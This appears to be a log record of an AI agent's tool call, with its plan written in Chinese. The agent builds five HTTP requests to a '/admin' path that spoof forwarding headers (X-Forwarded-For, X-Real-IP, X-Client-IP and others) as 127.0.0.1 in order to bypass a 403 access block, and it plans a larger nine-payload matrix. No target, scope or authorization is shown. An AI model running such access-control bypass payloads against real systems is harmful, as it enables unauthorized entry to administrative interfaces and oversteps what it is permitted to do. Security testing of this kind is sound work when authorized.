# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 对/admin注入5种转发头测试绕过

## Params

```json
{"@action":"tool_compose","human_readable_thought":"对/admin注入5种转发头测试绕过","identifier":"header_spoof_bypass_1to5","next_movements":[{"content":"HTTP头字段伪造绕过：9种payload矩阵测试/admin的403绕过","id":"header_spoof_test","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"x_forwarded_for\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /admin with X-Forwarded-For: 127.0.0.1\",\"depends_on\":[]},{\"call_id\":\"x_real_ip\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /admin with X-Real-IP: 127.0.0.1\",\"depends_on\":[]},{\"call_id\":\"x_client_ip\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /admin with X-Client-IP: 127.0.0.1\",\"depends_on\":[]},{\"call_id\":\"x_remote_ip\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /admin with X-Remote-IP: 127.0.0.1\",\"depends_on\":[]},{\"call_id\":\"x_originating_ip\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /admin with X-Originating-IP: 127.0.0.1\",\"depends_on\":[]}]"}
```

